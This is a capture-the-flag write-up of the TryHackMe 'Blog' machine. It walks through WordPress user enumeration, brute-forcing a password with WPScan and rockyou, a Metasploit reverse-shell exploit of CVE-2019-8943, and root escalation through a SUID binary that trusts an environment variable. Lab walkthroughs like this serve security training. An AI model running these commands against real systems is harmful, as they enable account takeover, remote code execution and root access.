# Blog Room

**Platform:** TryHackMe  
**Machine:** Blog  
**Difficulty:** Medium  
**Category:** Web & Linux Privilege Escalation

<img width="1703" height="312" alt="image" src="https://github.com/user-attachments/assets/0d9b928d-0809-4e8f-93b2-4d921f74000b" />

## Description

Billy Joel made a blog on his home computer and has started working on it.  It's going to be so awesome!

Enumerate this box and find the 2 flags that are hiding on it!  Billy has some weird things going on his laptop.  Can you maneuver around and get what you need?  Or will you fall down the rabbit hole...

## Steps

### 1. Port Scanning

First, I took the machine IP and added it to the hosts file (/etc/hosts) so I could access the target using its domain name.

```
sudo nano /etc/hosts
```
Add:
```
MACHINE_IP blog.thm
```
Now let's start with an Nmap scan to identify the open ports.

```
nmap -Pn blog.thm
```

The scan revealed four open ports.

Since HTTP was available on port 80, and I love web penetration testing, I decided to start with the web service.

### 2. Web Enumeration

I opened the website in my browser and discovered that it was built using WordPress CMS.

For your info:

***Content Management System (CMS): A program that allows the creation, management, modification and dissemination of digital content through websites and digital channels easily without the need to write the code manually for each update***


I remembered reading that developers sometimes leave the /xmlrpc.php endpoint accessible without properly restricting it. This endpoint can expose functionality that may be abused, including authentication operations.

So, I decided to investigate it by crafting a request.

I found that the endpoint accepted POST requests with the text/xml content type. However, after testing it, this approach didn't help me achieve anything useful.

So, let's change our approach...

While exploring the website, I found the WordPress login page.

And that gave me another idea:

**What if we could brute-force the login credentials?**

Before trying passwords, we need to discover valid usernames.

### 3. WordPress User Enumeration (WPScan)

I decided to use WPScan, a WordPress security scanner that can enumerate users, plugins, themes, and known vulnerabilities.

You can follow the installation instructions in the official repository:

[WPScan GitHub Repository](https://github.com/wpscanteam/wpscan/)

I used Docker to run WPScan and enumerate WordPress users:

```
docker run -it --rm -v wpscan-db:/wpscan/.cache/wpscan/db wpscanteam/wpscan --url https://blog.thm/ --enumerate u
```

The result revealed four usernames, which we could use during the login process.

<img width="1282" height="776" alt="image" src="https://github.com/user-attachments/assets/446e5a9e-1272-47bc-b840-5dcca7457403" />


It also identified the WordPress version:

```
WordPress 5.0
```

Great! Now we have some usernames and the WordPress version.

### 4. Password Brute-Forcing

I returned to the login page and tried entering:

```
Username: admin
Password: anything
```

The application told me that the username was incorrect.

Then I tried the first username discovered by WPScan:

```
Username: kwheel
Password: anything
```

This time, the application told me that the password was incorrect.

So, we can conclude that kwheel is a valid username.

<img width="716" height="534" alt="image" src="https://github.com/user-attachments/assets/9c91a82f-7618-4cfd-9d58-bfca92068a2a" />

###### different authentication error messages reveal whether a username exists.

#### Trying Hydra and WPScan

At first, I tried using Hydra to brute-force the WordPress login, but it was slow in my case.

So, I decided to use WPScan again, but this time for password brute-forcing instead of user enumeration.

I used the rockyou wordlist and the username we had discovered:

```
wpscan --url http://blog.thm \
  --passwords /usr/share/wordlists/rockyou.txt \
  --usernames kwheel
```

Alhamdulillah, WPScan found a valid username and password combination:

```
[!] Valid Combinations Found:
| Username: kwheel
| Password: cutiepie1
```

<img width="1234" height="752" alt="image" src="https://github.com/user-attachments/assets/b8eda061-9cd9-492b-9320-e4ab13e516a0" />

Let's go back to the login page and try these credentials.

Alhamdulillah, we successfully logged in to the WordPress dashboard.

<img width="1827" height="850" alt="image" src="https://github.com/user-attachments/assets/b8729007-d85e-4726-b00f-17dc5098da64" />


### 5. Exploiting WordPress

Now that we have authenticated access, let's search for vulnerabilities affecting the WordPress version we discovered.

The target is running WordPress 5.0, and I found an interesting vulnerability:

**CVE-2019-8943 - WordPress Crop Image Remote Code Execution**

Reference: [WordPress Core 5.0 Crop Image Shell Upload](https://pentest-tools.com/vulnerabilities-exploits/wordpress-core-500-crop-image-shell-upload_23756)

The vulnerability involves an authenticated image-cropping feature that can be abused through a path traversal vulnerability. When combined with CVE-2019-8944, which affects the handling of uploaded image files, the attack chain can lead to remote code execution.

Since we already have valid WordPress credentials, we have what we need to attempt this attack.

And luckily, I found a Metasploit module for it!

#### Exploitation with Metasploit

First, let's launch Metasploit:

```
msfconsole
```

Search for the vulnerability:

```
search CVE-2019-8943
```
If it appears as result 0:
```
use 0
```
Before running the exploit, let's check the available options:

```
show options
```

Configure the target and authentication details:

```
set RHOSTS blog.thm
set RPORT 80
set USERNAME kwheel
set PASSWORD cutiepie1
set LHOST YOUR_TUN0_IP
set LPORT 4444
```
To find your TryHackMe VPN IP, you can use:

```
ifconfig   --> use the appeared (tun) IP
```
Finally, execute the exploit:
```
exploit
```
<img width="1190" height="669" alt="image" src="https://github.com/user-attachments/assets/10f0be43-e7a2-4de2-ba88-3101ffe7cbfe" />

Alhamdulillah! We successfully obtained a Meterpreter session.

<img width="1244" height="562" alt="image" src="https://github.com/user-attachments/assets/9d73c426-27d4-4269-ae91-155d2efcfa31" />

#### Verifying Initial Access

Let's check which user we are running as:

```
id
```
The output showed:
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

We have initial access to the machine as www-data.

But we are not root yet, so let's continue enumerating the system and look for a privilege escalation opportunity.

### 6. SUID Binary Exploitation

One of the first things I like to check after obtaining a Linux shell is the list of SUID binaries.

A SUID executable runs with the effective privileges of its file owner rather than the privileges of the user executing it. Therefore, a SUID binary owned by root may provide a privilege escalation opportunity if it contains a vulnerability or an insecure design.

I used the following command to search for SUID files:

```
find / -perm -4000 -type f 2>/dev/null
```

Among the results, I found an interesting binary:

```
/usr/bin/checker
```

You can use the following write-up for Linux Privilege Escalation:

[Linux Privilege Escalation](https://medium.com/@abhimistry06/linux-privilege-escalation-a-practical-guide-for-hackers-and-defenders-52343a0422e7)

#### Inspecting the Checker Binary

First, I checked its permissions:

```
ls -la /usr/bin/checker
```

The output showed:

```text
-rwsr-sr-x 1 root root 8432 May 26 2020 /usr/bin/checker
```

Notice the s in the permissions. This indicates that the SUID and SGID bits are set.

The binary is owned by root, which makes it worth investigating.

Next, I checked its file type:

```
file /usr/bin/checker
```

The output identified it as a 64-bit ELF executable with SUID and SGID permissions.

#### Understanding the Vulnerability with ltrace

To understand what the binary does internally, I decided to use -My Ninja- ltrace.

ltrace is a debugging utility that displays calls to dynamically linked library functions. It can help us understand how a program interacts with library functions and what arguments it passes to them.

I executed:

```
ltrace /usr/bin/checker
```

The output was:

```
getenv("admin") = nil
puts("Not an Admin") = 13
Not an Admin
+++ exited (status 0) +++
```
The binary calls getenv() to retrieve an environment variable named admin.

Since this variable is not set in my current environment, getenv() returns NULL, and the program prints:

```
Not an Admin
```

**What if I define this environment variable myself and set its value to 1?**

Let's try it

#### Exploitation

First, I set the environment variable:

```
export admin=1
```

Then, I executed the binary again:

```
/usr/bin/checker
```

Now, let's verify our privileges:

```
id
```

Voilaaaa!! The output showed:

```
uid=0(root) gid=33(www-data) groups=33(www-data)
```

Alhamdulillah, we successfully escalated our effective UID to root.

let's retrieve the root flag:

```bash
cat /root/root.txt
```

Now, let's find the user flag.

There was a clue indicating that the user flag was not located in the expected user home directory. Instead of guessing its location, I decided to search the filesystem:

```
find / -type f -name user.txt 2>/dev/null
```

And there it is!

```
/media/usb/user.txt
```

Let's read it:

```
cat /media/usb/user.txt
```

We successfully retrieved the user flag as well.

<img width="1225" height="718" alt="image" src="https://github.com/user-attachments/assets/f8f0d859-e410-4ea6-90c9-6d41a70381b1" />

Alhamdulillah, The room successfully was solved!

<img width="799" height="104" alt="image" src="https://github.com/user-attachments/assets/d463a686-d5f9-44f3-85b1-0bb4accbb528" />

----

[The room link](https://tryhackme.com/room/blog)

See you in the next writeup, In sha Allah!

سبحانك اللهم وبحمدك، أشهد أن لا إله إلا أنت، أستغفرك وأتوب إليك.
